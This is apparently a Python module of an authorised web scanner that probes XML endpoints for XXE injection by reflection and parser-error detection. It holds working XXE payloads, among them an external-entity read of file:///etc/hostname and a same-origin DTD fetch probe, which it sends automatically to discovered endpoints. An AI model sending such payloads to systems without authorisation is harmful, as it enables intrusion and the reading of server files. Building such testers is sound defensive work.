"""
XML External Entity (XXE) injection tester — error-based and reflection-based.

Safety contract:
  * Payloads never reference an external attacker-controlled host; the only
    network-ish references are same-origin DTD paths on the target itself.
  * No destructive payloads: no file writes, no billion-laughs expansion,
    no exfiltration channel. The depth-3 payload requests a read of
    /etc/hostname only, and its result is never sent anywhere — detection
    relies on parser error markers or reflection inside the target's own
    response.
  * Findings are always labelled with the exact payload and the response
    evidence that produced them; nothing is inferred without a marker.

Detection outcomes:
  * confirmed  — the per-request unique marker is reflected in the response
                 (entity resolution observable), confidence High.
  * suspected  — a well-known XML parser error marker appears in the
                 response, confidence Medium. Treated as suspected because
                 framework error text alone can also appear in logs pages.
"""

import logging
import random
import string
from typing import Any, Dict, List, Optional

import requests

logger = logging.getLogger(__name__)

ERROR_MARKERS = [
    "XML Parsing Error",
    "SAXParseException",
    "simplexml",
    "lxml",
    "xml.parsers",
    "not well-formed",
    "undefined entity",
    "external entity",
    "failed to load external entity",
    "Invalid XML",
    "XMLSyntaxError",
]

XML_PATH_HINTS = ("xml", "soap", "parse", "import", "upload", "api")


def _marker() -> str:
    return "xxe" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))


class XXETester:
    """Error/reflection-based XXE tester for XML-accepting endpoints."""

    def __init__(self, timeout: int = 8, verify_ssl: bool = True):
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self.session = requests.Session()

    # ── payload construction ─────────────────────────────────────────────────

    @staticmethod
    def _payloads(marker: str, depth: int, target_url: str) -> List[Dict[str, str]]:
        origin = "/".join(target_url.split("/")[:3]) or target_url
        payloads = [
            {
                "payload": f'<?xml version="1.0"?><root>&{marker}u;</root>',
                "strategy": "undeclared-entity error probe",
                "confidence": 70,
                "basis": "error",
            },
            {
                "payload": (
                    f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY {marker}d SYSTEM '
                    f'"{origin}/nonexistent-dtd-{marker}">]><root>&{marker}d;</root>'
                ),
                "strategy": "same-origin external DTD fetch probe",
                "confidence": 72,
                "basis": "error",
            },
        ]
        if depth >= 3:
            payloads.append({
                "payload": (
                    f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY {marker}f SYSTEM '
                    f'"file:///etc/hostname">]><root>&{marker}f;</root>'
                ),
                "strategy": "local file entity read probe (non-destructive)",
                "confidence": 68,
                "basis": "error",
            })
        return payloads

    # ── request helpers ──────────────────────────────────────────────────────

    def _post_xml(self, url: str, payload: str):
        try:
            return self.session.post(
                url, data=payload, timeout=self.timeout,
                verify=self.verify_ssl,
                headers={"Content-Type": "application/xml"},
            )
        except requests.RequestException:
            return None

    def _get_param(self, url: str, payload: str):
        try:
            return self.session.get(
                url, params={"xml": payload}, timeout=self.timeout,
                verify=self.verify_ssl,
            )
        except requests.RequestException:
            return None

    # ── endpoint discovery heuristics ────────────────────────────────────────

    @staticmethod
    def _is_xml_candidate(url: str) -> bool:
        low = url.lower()
        return any(hint in low for hint in XML_PATH_HINTS)

    # ── public API ───────────────────────────────────────────────────────────

    def test_url(self, url: str, depth: int = 1) -> List[Dict[str, Any]]:
        """Probe a single endpoint with safe XXE payloads."""
        findings: List[Dict[str, Any]] = []
        marker = _marker()

        for spec in self._payloads(marker, depth, url):
            resp = self._post_xml(url, spec["payload"])
            if resp is None or resp.status_code in (404, 405, 415):
                resp = self._get_param(url, spec["payload"])
            if resp is None:
                continue

            body = resp.text or ""
            reflected = marker in body
            error_hit = next((m for m in ERROR_MARKERS if m.lower() in body.lower()), None)

            if not (reflected or error_hit):
                continue

            if reflected:
                status = "confirmed"
                evidence = (
                    f"Entity-resolution marker '{marker}' reflected in response body "
                    f"(strategy: {spec['strategy']})."
                )
                conf = max(spec["confidence"], 88)
                methods = ["reflection"]
                fp_risk = 0.10
            else:
                status = "suspected"
                evidence = (
                    f"XML parser error marker '{error_hit}' present in response "
                    f"(strategy: {spec['strategy']})."
                )
                conf = spec["confidence"]
                methods = ["error-based"]
                fp_risk = 0.35

            findings.append({
                "type": "XML External Entity (XXE)",
                "severity": "High",
                "url": url,
                "endpoint": url,
                "method": resp.request.method,
                "parameter": "request-body/xml",
                "payload": spec["payload"][:300],
                "response_snippet": body[:200],
                "evidence": evidence,
                "status": status,
                "confidence_score": conf,
                "confidence_level": "High" if conf >= 80 else ("Medium" if conf >= 70 else "Low"),
                "detection_methods": methods,
                "verification_steps": [
                    f"Re-submit the payload to {url} and observe entity resolution in the response.",
                    "Confirm the XML parser configuration disables DTD/external entities.",
                ],
                "false_positive_risk": fp_risk,
                "module": "XXE Testing",
            })
            break  # one finding per endpoint is sufficient

        return findings

    def test_target(self, target_url: str, depth: int = 1,
                    discovered_endpoints: Optional[List[Dict[str, Any]]] = None) -> List[Dict[str, Any]]:
        """Convenience entrypoint: probe the target and XML-hinted endpoints."""
        urls = [target_url.rstrip("/") + "/xml", target_url]
        for ep in discovered_endpoints or []:
            u = ep.get("url", "") if isinstance(ep, dict) else str(ep)
            if u and self._is_xml_candidate(u) and u not in urls:
                urls.append(u)
        findings: List[Dict[str, Any]] = []
        for u in urls[:6]:
            findings.extend(self.test_url(u, depth=depth))
        return findings
